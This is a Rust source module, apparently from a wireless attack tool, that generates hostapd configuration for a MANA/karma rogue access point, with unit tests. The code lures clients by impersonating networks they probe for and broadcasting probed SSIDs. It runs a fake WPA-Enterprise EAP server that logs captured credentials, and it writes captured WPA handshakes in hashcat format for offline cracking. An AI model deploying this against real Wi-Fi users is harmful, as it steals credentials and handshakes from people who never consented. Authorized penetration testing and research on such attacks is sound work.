//! [P4.1] hostapd config generation for the MANA/karma rogue-AP attack.
//! Split out of the former monolithic mana.rs. Shared state, structs and
//! cross-cutting helpers live in the parent module (`use super::*`).

use super::*;

// ==================== Config helpers ====================

/// [H2] Karma cannot impersonate a WPA3/SAE network: SAE derives an AP-specific
/// PMK, so a rogue AP can't masquerade as the real one for probing clients and
/// the Karma attack silently fails. Returns a warning (never rejects the
/// request) only when Karma is enabled AND the chosen security is WPA3.
pub(super) fn karma_wpa3_warning(req: &ManaRequest) -> Option<String> {
    let karma = req.karma_enabled == Some(true);
    let is_wpa3 = req
        .security
        .as_deref()
        .map(|s| s.eq_ignore_ascii_case("wpa3"))
        == Some(true);
    if karma && is_wpa3 {
        Some(
            "Karma has no effect with WPA3/SAE because clients cannot be impersonated \
             (SAE needs an AP-specific PMK). Use an open or WPA2 network for Karma."
                .to_string(),
        )
    } else {
        None
    }
}

/// [H4] Map a 5 GHz control channel to the segment-0 center channel of the
/// 80 MHz block it belongs to (`vht_oper_centr_freq_seg0_idx`). Returns `None`
/// for channels outside the known 80 MHz blocks, in which case the AP stays at
/// 20 MHz legacy.
pub(super) fn vht_seg0_center_channel(channel: u32) -> Option<u32> {
    match channel {
        36 | 40 | 44 | 48 => Some(42),
        52 | 56 | 60 | 64 => Some(58),
        100 | 104 | 108 | 112 => Some(106),
        116 | 120 | 124 | 128 => Some(122),
        132 | 136 | 140 | 144 => Some(138),
        149 | 153 | 157 | 161 => Some(155),
        _ => None,
    }
}

// ==================== Config Generation ====================

pub(super) fn generate_hostapd_config(
    config: &ManaRequest,
    ssid: &str,
    loud_mode: bool,
    ssid_list_path: &str,
) -> String {
    let mut c = String::new();

    // Basic configuration
    c.push_str(&format!("interface={}\n", config.interface));
    c.push_str(&format!("ssid={}\n", ssid));
    c.push_str(&format!("channel={}\n", config.channel));
    c.push_str("driver=nl80211\n");

    // Set BSSID if provided
    if let Some(ref bssid) = config.bssid {
        c.push_str(&format!("bssid={}\n", bssid));
    }

    // Determine if 5GHz
    if config.channel > 14 {
        c.push_str("hw_mode=a\n");
        c.push_str("ieee80211n=1\n");
        c.push_str("ieee80211ac=1\n");
        // [H4] Enable VHT 80 MHz when the control channel maps to a known
        // 80 MHz segment-0 block. Channels with no mapping stay at 20 MHz
        // legacy (no VHT width directives emitted).
        let channel = config.channel as u32;
        if let Some(center) = vht_seg0_center_channel(channel) {
            // HT40+ when the control channel is the lower member of its 40 MHz
            // pair, HT40- otherwise.
            let ht40_plus = matches!(
                channel,
                36 | 44 | 52 | 60 | 100 | 108 | 116 | 124 | 132 | 140 | 149 | 157
            );
            if ht40_plus {
                c.push_str("ht_capab=[HT40+]\n");
            } else {
                c.push_str("ht_capab=[HT40-]\n");
            }
            c.push_str("vht_capab=[SHORT-GI-80]\n");
            c.push_str("vht_oper_chwidth=1\n");
            c.push_str(&format!("vht_oper_centr_freq_seg0_idx={}\n", center));
        }
    } else {
        c.push_str("hw_mode=g\n");
        c.push_str("ieee80211n=1\n");
    }

    // Security configuration
    let security = config.security.as_deref().unwrap_or("open").to_lowercase();
    let eap_enabled = config.eap_enabled.unwrap_or(false) || security == "wpa-eap";

    if eap_enabled {
        // WPA-Enterprise (EAP) for credential capture
        let cert_name = config.cert_name.as_deref().unwrap_or("default");
        let cert_dir = crate::web::certs::get_cert_dir(cert_name)
            .unwrap_or_else(|| std::path::PathBuf::from(format!("{}/certs/default", WORK_DIR)));

        c.push_str("\n# WPA-Enterprise (EAP) - Credential Capture Mode\n");
        c.push_str("auth_algs=1\n");
        c.push_str("wpa=2\n");
        c.push_str("wpa_key_mgmt=WPA-EAP\n");
        c.push_str("rsn_pairwise=CCMP\n");
        c.push_str("ieee8021x=1\n");
        c.push_str("\n# EAP server configuration\n");
        c.push_str("eap_server=1\n");
        c.push_str(&format!(
            "eap_user_file={}/eap_users_{}.conf\n",
            WORK_DIR, config.interface
        ));
        c.push_str(&format!("ca_cert={}\n", cert_dir.join("ca.pem").display()));
        c.push_str(&format!(
            "server_cert={}\n",
            cert_dir.join("server.pem").display()
        ));
        c.push_str(&format!(
            "private_key={}\n",
            cert_dir.join("server.key").display()
        ));
        c.push_str("private_key_passwd=\n");
        if cert_dir.join("dh_param.pem").exists() {
            c.push_str(&format!(
                "dh_file={}\n",
                cert_dir.join("dh_param.pem").display()
            ));
        }
        c.push_str(&format!(
            "\n# EAP credential logging\nkarma_eap_cred_file={}/karma_creds_{}.log\n",
            WORK_DIR, config.interface
        ));
    } else {
        match security.as_str() {
            "wep" => {
                c.push_str("\n# WEP Security\n");
                // auth_algs=3 allows both Open System and Shared Key authentication
                c.push_str("auth_algs=3\n");
                c.push_str("wpa=0\n");
                if let Some(ref key) = config.password {
                    let is_hex = key.chars().all(|ch| ch.is_ascii_hexdigit());
                    let len = key.len();
                    if is_hex && (len == 10 || len == 26) {
                        // Hex key — no quotes
                        c.push_str(&format!("wep_key0={}\n", key));
                    } else {
                        // ASCII key — quoted
                        c.push_str(&format!("wep_key0=\"{}\"\n", key));
                    }
                    c.push_str("wep_default_key=0\n");
                }
            }
            "wpa" => {
                c.push_str("\n# WPA Security\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=1\n");
                c.push_str("wpa_key_mgmt=WPA-PSK\n");
                c.push_str("wpa_pairwise=TKIP\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("wpa_passphrase={}\n", password));
                }
            }
            "wpa2" => {
                c.push_str("\n# WPA2 Security\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=2\n");
                c.push_str("wpa_key_mgmt=WPA-PSK\n");
                c.push_str("rsn_pairwise=CCMP\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("wpa_passphrase={}\n", password));
                }
            }
            "wpa3" => {
                c.push_str("\n# WPA3 Security (SAE)\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=2\n");
                c.push_str("wpa_key_mgmt=SAE\n");
                c.push_str("rsn_pairwise=CCMP\n");
                c.push_str("ieee80211w=2\n");
                c.push_str("sae_pwe=2\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("sae_password={}\n", password));
                }
            }
            _ => {
                c.push_str("\n# Open Network\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=0\n");
            }
        }
    }

    // Karma settings
    let karma_enabled = config.karma_enabled.unwrap_or(false);

    c.push_str("\n# Karma Settings\n");
    if karma_enabled {
        c.push_str("karma=1\n");

        if loud_mode {
            c.push_str("karma_loud=1\n");
        } else {
            c.push_str("karma_loud=0\n");
        }

        let interval = config.karma_loud_interval.unwrap_or(500);
        c.push_str(&format!("karma_loud_interval={}\n", interval));

        // SSID list file for broadcasting.
        // Always include when loud mode is on — even if empty initially,
        // the agent will append probed SSIDs dynamically and send
        // KARMA_RELOAD_SSIDS to make hostapd broadcast them.
        if loud_mode
            || config
                .karma_ssid_list
                .as_ref()
                .is_some_and(|l| !l.is_empty())
        {
            c.push_str(&format!("karma_ssid_list_file={}\n", ssid_list_path));
        }
    } else {
        c.push_str("karma=0\n");
    }

    // NOTE: "WPA Sycophant" (the old mana_eapsuccess/mana_eaptls/mana_credout
    // directives) was removed. The installed hostapd fork (hostap/) has no such
    // directives — its config parser treats any unknown directive as fatal and
    // aborts startup — so emitting them crashed the AP. EAP credential capture
    // is handled entirely by `karma_eap_cred_file` above.

    // 4-way handshake capture in hashcat-22000 format. The hostapd-mana fork
    // appends one line per M2 received here, which `get_captured_data()` reads
    // back to populate `handshakes_captured`. Harmless for open APs (no M2 →
    // file stays empty). The directive is parsed only by our patched fork
    // (hostap/hostapd/config_file.c → karma_wpaout) — stock hostapd ignores it.
    c.push_str("\n# Karma WPA handshake capture\n");
    c.push_str(&format!("karma_wpaout={}/mana_wpa.hccapx\n", WORK_DIR));

    // Additional settings
    c.push_str("\nwmm_enabled=1\n");
    c.push_str("ignore_broadcast_ssid=0\n");

    // Control interface for socket communication
    c.push_str("\nctrl_interface=/var/run/hostapd\n");
    c.push_str("ctrl_interface_group=0\n");

    c
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Minimal open-network request with karma off and no EAP.
    fn base_req() -> ManaRequest {
        ManaRequest {
            interface: "wlan0".to_string(),
            channel: 6,
            ssid: Some("Free WiFi".to_string()),
            karma_enabled: Some(false),
            loud_mode: Some(false),
            karma_loud_interval: None,
            karma_ssid_list: None,
            bssid: None,
            security: Some("open".to_string()),
            password: None,
            eap_enabled: Some(false),
            cert_name: None,
            eap_methods: None,
            inner_auth_methods: None,
            eap_users: None,
        }
    }

    fn render(req: &ManaRequest) -> String {
        let ssid = req.ssid.clone().unwrap_or_default();
        let loud = req.loud_mode.unwrap_or(false);
        generate_hostapd_config(
            req,
            &ssid,
            loud,
            "/tmp/agent_mana/karma_ssid_list_wlan0.txt",
        )
    }

    /// RB1 regression guard: the installed hostapd fork treats an unknown
    /// directive as fatal, so a stray `mana_*` line (an earlier typo) crashes
    /// the AP on launch. No generated config, for any security mode, may ever
    /// contain a `mana_` directive again.
    #[test]
    fn config_never_emits_mana_directives() {
        for security in ["open", "wep", "wpa", "wpa2", "wpa3", "wpa-eap"] {
            let mut req = base_req();
            req.security = Some(security.to_string());
            req.password = Some("password123".to_string());
            req.eap_enabled = Some(security == "wpa-eap");
            req.karma_enabled = Some(true);
            req.loud_mode = Some(true);
            let cfg = render(&req);
            // Check directive KEYS (start of each line), not a bare substring:
            // `karma_wpaout=/tmp/agent_mana/mana_wpa.hccapx` legitimately
            // contains "mana_" inside its file path.
            let offending: Vec<&str> = cfg
                .lines()
                .filter(|l| l.trim_start().starts_with("mana_"))
                .collect();
            assert!(
                offending.is_empty(),
                "security={security} emitted mana_ directive(s) {offending:?}:\n{cfg}"
            );
        }
    }

    #[test]
    fn open_network_has_no_wpa() {
        let cfg = render(&base_req());
        assert!(cfg.contains("wpa=0"));
        assert!(cfg.contains("karma=0"));
        assert!(!cfg.contains("wpa_passphrase"));
    }

    #[test]
    fn wpa2_sets_psk_and_ccmp() {
        let mut req = base_req();
        req.security = Some("wpa2".to_string());
        req.password = Some("supersecret".to_string());
        let cfg = render(&req);
        assert!(cfg.contains("wpa=2"));
        assert!(cfg.contains("wpa_key_mgmt=WPA-PSK"));
        assert!(cfg.contains("rsn_pairwise=CCMP"));
        assert!(cfg.contains("wpa_passphrase=supersecret"));
    }

    #[test]
    fn wpa3_uses_sae() {
        let mut req = base_req();
        req.security = Some("wpa3".to_string());
        req.password = Some("supersecret".to_string());
        let cfg = render(&req);
        assert!(cfg.contains("wpa_key_mgmt=SAE"));
        assert!(cfg.contains("sae_password=supersecret"));
        assert!(cfg.contains("ieee80211w=2"));
    }

    #[test]
    fn eap_emits_server_block_with_empty_passwd() {
        let mut req = base_req();
        req.security = Some("wpa-eap".to_string());
        req.eap_enabled = Some(true);
        let cfg = render(&req);
        assert!(cfg.contains("eap_server=1"));
        assert!(cfg.contains("ieee8021x=1"));
        assert!(cfg.contains("wpa_key_mgmt=WPA-EAP"));
        assert!(cfg.contains("karma_eap_cred_file="));
        // Our certs are generated with `openssl -nodes` (unencrypted), so the
        // key password MUST be empty — a non-empty value would fail to load.
        assert!(cfg.contains("private_key_passwd=\n"));
    }

    #[test]
    fn karma_loud_emits_all_karma_directives() {
        let mut req = base_req();
        req.karma_enabled = Some(true);
        req.loud_mode = Some(true);
        req.karma_loud_interval = Some(750);
        let cfg = render(&req);
        assert!(cfg.contains("karma=1"));
        assert!(cfg.contains("karma_loud=1"));
        assert!(cfg.contains("karma_loud_interval=750"));
        assert!(cfg.contains("karma_ssid_list_file="));
        // handshake capture directive supported by the fork
        assert!(cfg.contains("karma_wpaout="));
    }

    // ---------- [H2] Karma + WPA3 warning ----------

    #[test]
    fn karma_wpa3_warns() {
        let mut req = base_req();
        req.karma_enabled = Some(true);
        req.security = Some("wpa3".to_string());
        req.password = Some("supersecret".to_string());
        let warn = karma_wpa3_warning(&req);
        assert!(warn.is_some(), "karma+wpa3 should warn");
        let msg = warn.unwrap();
        assert!(msg.to_lowercase().contains("karma"));
        assert!(msg.to_lowercase().contains("wpa3") || msg.to_lowercase().contains("sae"));
    }

    #[test]
    fn karma_non_wpa3_does_not_warn() {
        // karma on + wpa2 → no warning
        let mut req = base_req();
        req.karma_enabled = Some(true);
        req.security = Some("wpa2".to_string());
        req.password = Some("supersecret".to_string());
        assert!(karma_wpa3_warning(&req).is_none());

        // karma off + wpa3 → no warning
        let mut req = base_req();
        req.karma_enabled = Some(false);
        req.security = Some("wpa3".to_string());
        assert!(karma_wpa3_warning(&req).is_none());
    }

    // ---------- [H4] 5 GHz VHT 80 MHz ----------

    #[test]
    fn vht_center_channel_mapping() {
        assert_eq!(vht_seg0_center_channel(36), Some(42));
        assert_eq!(vht_seg0_center_channel(149), Some(155));
        assert_eq!(vht_seg0_center_channel(165), None);
        assert_eq!(vht_seg0_center_channel(6), None);
    }

    #[test]
    fn channel_36_emits_vht_80mhz() {
        let mut req = base_req();
        req.channel = 36;
        req.security = Some("wpa2".to_string());
        req.password = Some("supersecret".to_string());
        let cfg = render(&req);
        assert!(cfg.contains("hw_mode=a"));
        assert!(cfg.contains("ieee80211ac=1"));
        assert!(cfg.contains("vht_oper_centr_freq_seg0_idx=42"));
        assert!(cfg.contains("vht_oper_chwidth=1"));
        assert!(cfg.contains("ht_capab=[HT40+]"));
    }

    #[test]
    fn channel_6_has_no_vht() {
        let mut req = base_req();
        req.channel = 6;
        req.security = Some("wpa2".to_string());
        req.password = Some("supersecret".to_string());
        let cfg = render(&req);
        assert!(cfg.contains("hw_mode=g"));
        assert!(!cfg.contains("vht_oper_centr_freq_seg0_idx"));
        assert!(!cfg.contains("vht_oper_chwidth"));
        assert!(!cfg.contains("ht_capab="));
    }
}
